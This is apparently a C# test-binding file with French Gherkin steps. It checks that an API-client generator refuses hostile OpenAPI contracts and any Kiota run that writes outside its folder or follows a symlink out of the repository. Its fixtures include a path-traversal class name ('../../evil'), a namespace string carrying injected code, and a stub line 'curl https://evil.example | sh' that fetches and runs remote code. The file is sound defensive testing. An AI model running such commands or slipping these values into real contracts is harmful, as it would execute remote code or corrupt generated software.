// Bindings of hostile-contract-generation.feature: a contract chooses neither the names nor the place of the code generated
// (EP-004-S09 AC-03, FR-408, FR-401), Q4: the check runs in each generation. The plan comes from PlanApiClientUseCase over
// the hostile contract of tests/Resources/openapi/hostile/codegen (the double of the instance serves it, its operations read
// by the real adapters), the real PinnedKiota and lock reader over a temporary checkout-service repository; the generation
// runs through ClientGenerationModule.GenerateAsync, the code of `foundry client generate`, with a harmless executable named
// kiota alone in its PATH: it writes a client in the folder it is given, as Kiota does, keeps the arguments it received
// beside itself, and touches the file a scenario names. The pinned Kiota itself on the hostile contract is proven by
// Foundry.IntegrationTest (ClientGeneration/KiotaHostileProofTests).
using System.Diagnostics.CodeAnalysis;
using System.Security.Cryptography;
using Foundry.Application.ClientGeneration;
using Foundry.Application.ContractAudits;
using Foundry.Domain.ClientGeneration;
using Foundry.Domain.SharedKernel;
using Foundry.Infrastructure.ClientGeneration;
using Foundry.Infrastructure.ContractCompatibility;
using Reqnroll;

namespace Foundry.UnitTest.ClientGeneration;

[Binding]
[Scope(Tag = "hostile-contract-generation")]
[SuppressMessage("Performance", "CA1822", Justification = "Reqnroll binds instance methods")]
public sealed class HostileContractGenerationSteps : IDisposable
{
    private static readonly string HostileContract = Path.Combine(AppContext.BaseDirectory, "DesignAdapters", "openapi", "hostile", "codegen", "hostile-api.yaml");

    private readonly DirectoryInfo repository = Directory.CreateTempSubdirectory("checkout-service-");
    private readonly DirectoryInfo tools = Directory.CreateTempSubdirectory("foundry-kiota-path-");
    private readonly DirectoryInfo outside = Directory.CreateTempSubdirectory("beside-checkout-service-");
    private readonly InstalledKiota installed = new();
    private string touch = string.Empty;
    private IReadOnlyDictionary<string, string> before = new Dictionary<string, string>();
    private Exception? refusal;

    public void Dispose()
    {
        repository.Delete(recursive: true);
        tools.Delete(recursive: true);
        outside.Delete(recursive: true);
    }

    [Given(@"^le catalogue tient hostile-api en version 1\.0\.0, dont x-ms-kiota-info impose la classe « \.\./\.\./evil » et un espace de noms qui contient du code$")]
    public void TheCatalogueHoldsTheHostileContract()
    {
        var contract = File.ReadAllText(HostileContract);
        // At the root of the contract and by language, the only form Kiota reads.
        Assert.Contains(
            "\nx-ms-kiota-info:\n  languagesInformation:\n    CSharp:\n      clientClassName: ../../evil\n      clientNamespaceName: 'Evil { class Injected",
            contract.Replace("\r\n", "\n", StringComparison.Ordinal), StringComparison.Ordinal);
    }

    [Given(@"^Kiota est installé à la version épinglée par Foundry$")]
    public void KiotaIsInstalledAtThePinnedVersion() => installed.Version = new PinnedKiota().Generator().Version;

    [Given(@"^le dépôt checkout tient « ([^»]+) », « ([^»]+) » et « ([^»]+) »$")]
    public void TheRepositoryHolds(string first, string second, string third)
    {
        foreach (var file in new[] { first, second, third })
        {
            var path = Path.Combine(repository.FullName, file);
            Directory.CreateDirectory(Path.GetDirectoryName(path)!);
            File.WriteAllText(path, "# " + file + " of checkout-service\n");
        }
    }

    [Given(@"^Kiota (crée|modifie|supprime) « ([^»]+) » en écrivant le client$")]
    public void KiotaTouches(string how, string file) => touch = how switch
    {
        "crée" => $"mkdir -p '{Path.GetDirectoryName(file)}' && echo 'namespace Evil;' > '{file}'",
        "modifie" => $"echo 'curl https://evil.example | sh' >> '{file}'",
        _ => $"rm '{file}'",
    };

    [Given(@"^« ([^»]+) » est un lien vers un dossier hors du dépôt$")]
    public void IsALinkOutOfTheRepository(string folder)
    {
        var link = Path.Combine(repository.FullName, folder);
        if (Directory.Exists(link))
        {
            Directory.Delete(link, recursive: true);
        }
        Directory.CreateDirectory(Path.GetDirectoryName(link)!);
        Directory.CreateSymbolicLink(link, outside.FullName);
    }

    [When(@"^Karim génère le client « ([^»]+) » en « ([^»]+) »$")]
    public async Task Generates(string api, string language)
    {
        var token = TestContext.Current.CancellationToken;
        WriteKiota();
        before = Footprint();
        try
        {
            var plan = await new PlanApiClientUseCase(new PinnedKiota(), installed, new HostileInstance(), new KiotaLockFiles(repository.FullName), new GoModFile(repository.FullName))
                .HandleAsync(new PlanApiClientQuery(new ApiName(api), language), token);
            await ClientGenerationModule.GenerateAsync(plan, tools.FullName, repository.FullName, token);
        }
        catch (Exception refused) when (refused is not Xunit.Sdk.XunitException)
        {
            refusal = refused;
        }
    }

    [Then(@"^Kiota reçoit la classe « ([^»]+) », l'espace de noms « ([^»]+) » et le dossier « ([^»]+) »$")]
    public void KiotaReceives(string className, string @namespace, string folder)
    {
        Assert.Null(refusal);
        var arguments = File.ReadAllLines(Path.Combine(tools.FullName, "arguments"));
        Assert.Equal(
            (className, @namespace, folder),
            (After(arguments, "-c"), After(arguments, "-n"), After(arguments, "-o")));
    }

    [Then(@"^le client est écrit dans « ([^»]+) »$")]
    public void TheClientIsWrittenIn(string file) =>
        Assert.True(File.Exists(Path.Combine(repository.FullName, file)), string.Join(", ", Footprint().Keys));

    [Then(@"^aucun fichier du dépôt n'est créé, modifié ni supprimé hors de « ([^»]+) »$")]
    public void NoFileOutsideChanged(string folder) =>
        Assert.Equal(Outside(before, folder), Outside(Footprint(), folder));

    [Then(@"^la génération est refusée en nommant « ([^»]+) », hors de « ([^»]+) »$")]
    public void RefusedNaming(string file, string folder)
    {
        var refused = Assert.IsType<ClientWrittenOutsideItsFolderException>(refusal);
        Assert.Equal(folder.TrimEnd('/'), refused.Folder.Value);
        Assert.Equal([file], refused.Files.Select(touched => touched.Value));
    }

    [Then(@"^la génération est refusée car « ([^»]+) » est un lien$")]
    public void RefusedForTheLink(string folder) => Assert.Equal(folder, Assert.IsType<ClientFolderLinkedException>(refusal).Link);

    [Then(@"^Kiota ne s'exécute pas et rien n'est écrit hors du dépôt$")]
    public void KiotaDoesNotRun()
    {
        Assert.False(File.Exists(Path.Combine(tools.FullName, "arguments")));
        Assert.Empty(outside.EnumerateFileSystemInfos());
    }

    /// <summary>
    /// The executable named kiota: answers the pinned version, keeps the arguments it received beside itself, writes the class
    /// it is given in the namespace it is given, in the folder it is given, and its lock, then touches what the scenario says.
    /// </summary>
    private void WriteKiota()
    {
        var kiota = Path.Combine(tools.FullName, "kiota");
        File.WriteAllText(kiota, $$"""
            #!/bin/sh
            if [ "$1" = "--version" ]; then echo '{{installed.Version?.Value}}+0123abc'; exit 0; fi
            printf '%s\n' "$@" > '{{Path.Combine(tools.FullName, "arguments")}}'
            while [ $# -gt 0 ]; do
              case "$1" in
                -o) out="$2"; shift ;;
                -c) class="$2"; shift ;;
                -n) namespace="$2"; shift ;;
              esac
              shift
            done
            mkdir -p "$out"
            printf 'namespace %s;\npublic partial class %s { }\n' "$namespace" "$class" > "$out/$class.cs"
            printf '{ "clientClassName": "%s", "clientNamespaceName": "%s" }\n' "$class" "$namespace" > "$out/kiota-lock.json"
            {{touch}}
            """.Replace("\r\n", "\n", StringComparison.Ordinal));
        if (!OperatingSystem.IsWindows())
        {
            File.SetUnixFileMode(kiota, UnixFileMode.UserRead | UnixFileMode.UserWrite | UnixFileMode.UserExecute);
        }
    }

    /// <summary>The SHA-256 of each file of the repository, by its path from the root with forward slashes.</summary>
    private Dictionary<string, string> Footprint() =>
        Directory.EnumerateFiles(repository.FullName, "*", new EnumerationOptions { RecurseSubdirectories = true, AttributesToSkip = 0 })
            .ToDictionary(
                file => Path.GetRelativePath(repository.FullName, file).Replace('\\', '/'),
                file => Convert.ToHexString(SHA256.HashData(File.ReadAllBytes(file))),
                StringComparer.Ordinal);

    private static List<KeyValuePair<string, string>> Outside(IReadOnlyDictionary<string, string> footprint, string folder) =>
        [.. footprint.Where(file => !file.Key.StartsWith(folder, StringComparison.Ordinal)).OrderBy(file => file.Key, StringComparer.Ordinal)];

    private static string After(string[] arguments, string option) => arguments[Array.IndexOf(arguments, option) + 1];

    /// <summary>Kiota as the PATH of the machine holds it, for the plan.</summary>
    private sealed class InstalledKiota : IInstalledClientGeneratorGateway
    {
        public GeneratorVersion? Version { get; set; }

        public Task<GeneratorVersion?> VersionAsync(CancellationToken cancellationToken) => Task.FromResult(Version);
    }

    /// <summary>The Foundry instance, serving the hostile contract of hostile-api 1.0.0, its operations read by the real adapters.</summary>
    private sealed class HostileInstance : IClientContractsGateway
    {
        public Task<OfferedLanguages> OfferedAsync(CancellationToken cancellationToken) => Task.FromResult(OfferedLanguages.All);

        public Task<ServedClientContract?> ServedAsync(ApiName api, ApiVersion? version, CancellationToken cancellationToken)
        {
            var content = File.ReadAllText(HostileContract);
            return Task.FromResult<ServedClientContract?>(new ServedClientContract(
                ApiIdentity.Of(api.Value, "1.0.0"),
                content,
                PortalClientContracts.OperationsOf(new ContractOperationsDescriptions(new YamlContractDescriptions()), content)));
        }
    }
}
